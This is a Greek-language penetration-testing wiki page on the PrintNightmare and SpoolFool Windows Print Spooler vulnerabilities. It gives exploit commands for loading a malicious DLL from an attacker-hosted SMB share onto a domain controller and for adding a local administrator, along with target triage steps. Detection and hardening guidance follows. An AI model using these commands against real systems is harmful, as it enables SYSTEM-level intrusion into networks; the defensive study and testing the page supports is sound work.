# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE του Windows Print Spooler)

{{#include ../../banners/hacktricks-training.md}}

> Το PrintNightmare είναι η συλλογική ονομασία μιας οικογένειας ευπαθειών στην υπηρεσία Windows **Print Spooler** , οι οποίες επιτρέπουν **εκτέλεση αυθαίρετου κώδικα ως SYSTEM** και, όταν είναι δυνατή η πρόσβαση στον spooler μέσω RPC, **απομακρυσμένη εκτέλεση κώδικα (RCE) σε ελεγκτές τομέα και διακομιστές αρχείων**. Τα CVE που έχουν γίνει αντικείμενο της ευρύτερης εκμετάλλευσης είναι τα **CVE-2021-1675** (αρχικά ταξινομημένο ως LPE) και **CVE-2021-34527** (πλήρες RCE). Μεταγενέστερα ζητήματα, όπως τα **CVE-2021-34481 («Point & Print»)** και **CVE-2022-21999 («SpoolFool»)** , αποδεικνύουν ότι η επιφάνεια επίθεσης απέχει ακόμη πολύ από το να έχει κλείσει.

Αν αναζητάτε **εξαναγκασμό ελέγχου ταυτότητας / αναμετάδοση** μέσω του spooler αντί για **RCE/LPE μέσω προγραμμάτων οδήγησης**, δείτε [αυτήν την άλλη σελίδα σχετικά με την κατάχρηση εξαναγκασμού εκτυπωτή](printers-spooler-service-abuse.md). Αυτή η σελίδα εστιάζει στη **φόρτωση προγραμμάτων οδήγησης / DLL ως SYSTEM**.

Για το ξεχωριστό **heap overflow κατά την απαρίθμηση φορμών** και τον περιορισμό προσβασιμότητας εντός διεργασίας που απαιτεί δικαιώματα διαχειριστή και `SeDebugPrivilege`, δείτε το [μήκη εξόδου που δηλώνονται από τον καλούντα και συμβολοσειρές που τοποθετούνται από το τέλος προς την αρχή](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Ευάλωτα στοιχεία και CVE

| Έτος | CVE | Σύντομη ονομασία | Τεχνική | Σημειώσεις |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|«PrintNightmare #1»|LPE|Διορθώθηκε στην αθροιστική ενημέρωση Ιουνίου 2021, αλλά παρακάμφθηκε με το CVE-2021-34527|
|2021|CVE-2021-34527|«PrintNightmare»|RCE/LPE|Το `AddPrinterDriverEx` επιτρέπει σε πιστοποιημένους χρήστες να φορτώσουν ένα DLL προγράμματος οδήγησης από απομακρυσμένο κοινόχρηστο πόρο· μετά τον Αύγουστο του 2021, αυτό συνήθως απαιτεί αποδυναμωμένες πολιτικές Point & Print|
|2021|CVE-2021-34481|«Point & Print»|LPE|Εγκατάσταση μη υπογεγραμμένων προγραμμάτων οδήγησης από χρήστες που δεν είναι διαχειριστές|
|2022|CVE-2022-21999|«SpoolFool»|LPE|Αυθαίρετη δημιουργία καταλόγου → εισαγωγή DLL — λειτουργεί μετά τις ενημερώσεις του 2021|

Όλα εκμεταλλεύονται μία από τις **μεθόδους RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) ή τις σχέσεις εμπιστοσύνης στο **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Τεχνικές εκμετάλλευσης

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Απομακρυσμένη παραβίαση ελεγκτή τομέα (CVE-2021-34527)

Ένας πιστοποιημένος, αλλά **μη προνομιούχος** χρήστης τομέα μπορεί να εκτελέσει αυθαίρετα DLL ως **NT AUTHORITY\SYSTEM** σε απομακρυσμένη υπηρεσία ουράς εκτύπωσης (συχνά στον DC), ως εξής:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Στα δημοφιλή PoC περιλαμβάνονται τα **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) και οι λειτουργικές μονάδες `misc::printnightmare / lsa::addsid` του Benjamin Delpy στο **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Τοπική κλιμάκωση προνομίων (οποιαδήποτε υποστηριζόμενη έκδοση Windows, 2021–2024)

Μπορείτε να καλέσετε το ίδιο API **τοπικά** για να φορτώσετε ένα πρόγραμμα οδήγησης από το `C:\Windows\System32\spool\drivers\x64\3\` και να αποκτήσετε προνόμια SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Σύγχρονη διαλογή σε συστήματα με ενημερώσεις

Σε ένα πλήρως ενημερωμένο σύστημα, τα δημόσια PoC του PrintNightmare συχνά αποτυγχάνουν, επειδή πλέον τα Windows εγκαθιστούν από προεπιλογή προγράμματα οδήγησης εκτυπωτή **μόνο από διαχειριστές** (`RestrictDriverInstallationToAdministrators=1` από τις 10 Αυγούστου 2021). Προτού δοκιμάσετε ένα exploit σε έναν στόχο, ελέγξτε πρώτα αν το περιβάλλον έχει αναιρέσει αυτήν την αλλαγή ασφαλείας για παλαιότερες εγκαταστάσεις εκτυπωτών:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Οι δύο πιο ενδιαφέρουσες ευάλωτες τιμές είναι συνήθως οι εξής:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Από Linux, επιβεβαιώστε γρήγορα ότι ο στόχος εκθέτει τις σχετικές διεπαφές RPC εκτύπωσης προτού εκτελέσετε ένα PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Ορισμένα νεότερα δημόσια εργαλεία προσφέρουν επίσης μια ασφαλέστερη ροή εργασίας **ελέγχου/καταχώρισης** πριν από την αποστολή ενός DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Αν εμφανιστεί το `RPC_E_ACCESS_DENIED` (`0x8001011b`) για χρήστη με χαμηλά προνόμια, συνήθως πρόκειται για την προεπιλεγμένη συμπεριφορά μετά το 2021 και όχι για αποτυχία μεταφοράς.

> Στα Windows 11 22H2 και νεότερα, καθώς και σε νεότερες εκδόσεις πελάτη, η απομακρυσμένη εκτύπωση χρησιμοποιεί από προεπιλογή **RPC μέσω TCP** , ενώ το **RPC μέσω επώνυμων σωληνώσεων** (`\PIPE\spoolss`) είναι απενεργοποιημένο, εκτός αν ενεργοποιηθεί ξανά ρητά. Ορισμένα παλαιότερα PoC και σημειώσεις εργαστηρίου εξακολουθούν να θεωρούν ότι η επώνυμη σωλήνωση είναι προσβάσιμη.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Κατάχρηση του Package Point & Print σε δίκτυα με «ενημερώσεις ασφαλείας»

Πολλά εταιρικά περιβάλλοντα παρέμειναν **ευάλωτα λόγω πολιτικής** μετά τις αρχικές ενημερώσεις του 2021, επειδή οι ροές εργασίας του helpdesk ή των διακομιστών εκτύπωσης εξακολουθούσαν να απαιτούν από μη διαχειριστές να εγκαθιστούν/ενημερώνουν προγράμματα οδήγησης. Στην πράξη, η τακτική επίθεσης γίνεται η εξής:

- Αν τα μηνύματα ασφαλείας είναι πλήρως απενεργοποιημένα, η **κλασική αυθαίρετη φόρτωση DLL μέσω PrintNightmare** εξακολουθεί να είναι η συντομότερη διαδρομή.
- Αν είναι ενεργοποιημένο το `Only use Package Point and Print`, συνήθως χρειάζεται να στραφείτε σε διαδρομή με **υπογεγραμμένο πρόγραμμα οδήγησης συμβατό με πακέτα** , αντί για απλή απόθεση DLL.<sup>[[3]](#references)</sup>
- Η έρευνα του 2024 έδειξε ότι το **`Package Point and Print - Approved servers` δεν αποτελεί από μόνο του αδιαπέραστο όριο εμπιστοσύνης**: αν ένας εισβολέας μπορεί να παραποιήσει ή να υποκλέψει την επίλυση ονομάτων για έναν εγκεκριμένο διακομιστή εκτύπωσης, τα θύματα μπορούν και πάλι να ανακατευθυνθούν σε κακόβουλο διακομιστή που περνά τους ελέγχους πολιτικής.<sup>[[4]](#references)</sup>
- Ακόμη και ο συνδυασμός ενίσχυσης UNC με υποχρεωτικό RPC-over-SMB μπορεί να αποδειχθεί εύθραυστος, επειδή τα σύγχρονα προγράμματα-πελάτες μπορεί να **επιστρέψουν σε RPC μέσω TCP**.<sup>[[4]](#references)</sup>

Γι’ αυτό η σύγχρονη εκμετάλλευση τύπου PrintNightmare αφορά συχνά περισσότερο την **κατάχρηση της πολιτικής ανάπτυξης εκτυπωτών σε εταιρικά περιβάλλοντα** παρά την αναπαραγωγή του αρχικού PoC του 2021 αυτούσιου.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – παράκαμψη των διορθώσεων του 2021

Οι ενημερώσεις κώδικα της Microsoft το 2021 απέκλεισαν την απομακρυσμένη φόρτωση προγραμμάτων οδήγησης, αλλά **δεν ενίσχυσαν τα δικαιώματα καταλόγων**. Το SpoolFool καταχράται την παράμετρο `SpoolDirectory` για να δημιουργήσει έναν αυθαίρετο κατάλογο στο `C:\Windows\System32\spool\drivers\`, να αποθέσει εκεί ένα DLL ωφέλιμου φορτίου και να αναγκάσει την υπηρεσία ουράς εκτύπωσης να το φορτώσει:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Το exploit λειτουργεί σε Windows 7 έως Windows 11 και Server 2012R2 έως 2022 με εγκατεστημένες όλες τις ενημερώσεις, πριν από τις ενημερώσεις του Φεβρουαρίου 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Ανίχνευση και διερεύνηση

* **Αρχεία καταγραφής PrintService** – ενεργοποιήστε το κανάλι *Microsoft-Windows-PrintService/Operational* και παρακολουθήστε το **Event ID 316** (προσθήκη/ενημέρωση προγράμματος οδήγησης, συνήθως περιλαμβάνει τα ονόματα των DLL) τόσο σε επιτυχημένες όσο και σε αποτυχημένες προσπάθειες. Συνδυάστε το με τα **Event ID 808/811** για αποτυχίες φόρτωσης ύποπτων λειτουργικών μονάδων/προγραμμάτων οδήγησης από την υπηρεσία ουράς εκτύπωσης.
* **Sysmon** – `Event ID 7` (φόρτωση εικόνας) ή `11/23` (εγγραφή/διαγραφή αρχείου) μέσα στο `C:\Windows\System32\spool\drivers\*` όταν η γονική διεργασία είναι η **spoolsv.exe**.
* **Ιεραρχία διεργασιών** – ενεργοποιήστε ειδοποίηση κάθε φορά που η **spoolsv.exe** εκκινεί τις `cmd.exe`, `rundll32.exe`, PowerShell ή οποιαδήποτε μη αναμενόμενη θυγατρική διεργασία χωρίς υπογραφή.
* **Τηλεμετρία δικτύου** – μη αναμενόμενες ανακτήσεις SMB από τη `spoolsv.exe` προς κοινόχρηστους πόρους που ελέγχονται από εισβολείς ή ασυνήθιστη κίνηση RPC εκτυπωτών από διακομιστές που δεν θα έπρεπε να λειτουργούν ως διακομιστές εκτύπωσης αποτελούν ενδείξεις υψηλής αξιοπιστίας.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Μετριασμός και ενίσχυση ασφάλειας

1. **Εγκαταστήστε ενημερώσεις!** – Εφαρμόστε την πιο πρόσφατη αθροιστική ενημέρωση σε κάθε κεντρικό υπολογιστή Windows όπου είναι εγκατεστημένη η υπηρεσία Print Spooler.
2. **Απενεργοποιήστε την υπηρεσία ουράς εκτύπωσης όπου δεν απαιτείται**, ιδιαίτερα στους ελεγκτές τομέα:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Αποκλείστε τις απομακρυσμένες συνδέσεις** , επιτρέποντας παράλληλα την τοπική εκτύπωση – Πολιτική ομάδας: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Περιορίστε το Point & Print μόνο στους διαχειριστές** , ορίζοντας:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Λεπτομερείς οδηγίες στο Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Εάν οι επιχειρηματικές απαιτήσεις επιβάλλουν `RestrictDriverInstallationToAdministrators=0`, θεωρήστε κάθε άλλη πολιτική εκτυπωτών ως **μόνο μερικό μέτρο μετριασμού**. Τουλάχιστον, προτιμήστε **προγράμματα οδήγησης συμβατά με πακέτα**, ενεργοποιήστε την επιλογή **Only use Package Point and Print** και περιορίστε τους **Package Point and Print - Approved servers** σε ρητά καθορισμένους διακομιστές εκτύπωσης εντός του δάσους.<sup>[[3]](#references)</sup>
6. **Μην αναιρείτε την προστασία απορρήτου RPC των εκτυπωτών** μόνο και μόνο για να διορθώσετε προβληματικές αντιστοιχίσεις εκτυπωτών. Τα περιβάλλοντα που ορίζουν το `RpcAuthnLevelPrivacyEnabled=0` αναιρούν ενισχύσεις ασφαλείας που προστέθηκαν για το **CVE-2021-1678** και συνήθως απαιτούν πρόσθετο έλεγχο κατά τη διάρκεια μιας αξιολόγησης.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Σχετική έρευνα / εργαλεία

* Μονάδες [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – τυπική υλοποίηση Impacket με λειτουργίες `-check`, `-list` και `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – περιτύλιγμα με ενσωματωμένη παράδοση μέσω SMB, υποστήριξη πολλών στόχων και λειτουργίες `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – κατάχρηση ευάλωτων προγραμμάτων οδήγησης εκτυπωτών που φέρνει ο ίδιος ο χρήστης, μέσω του Point & Print με πακέτα
* Εκμετάλλευση και ανάλυση του SpoolFool
* Μικροδιορθώσεις 0patch για το SpoolFool και άλλα σφάλματα του spooler

Αν θέλετε να **εξαναγκάσετε έλεγχο ταυτότητας** μέσω του spooler αντί να φορτώσετε ένα πρόγραμμα οδήγησης, μεταβείτε στην [κατάχρηση της υπηρεσίας spooler εκτυπωτή](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Microsoft – KB5005652: Διαχείριση της νέας προεπιλεγμένης συμπεριφοράς εγκατάστασης προγραμμάτων οδήγησης μέσω Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Όλιβερ Λιακ – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Πρακτικός οδηγός για το PrintNightmare το 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – Το PrintNightmare δεν έχει τελειώσει ακόμα](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Αξιοποίηση της αντίστροφης μηχανικής ER 11 (πλήρες PDF έρευνας)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
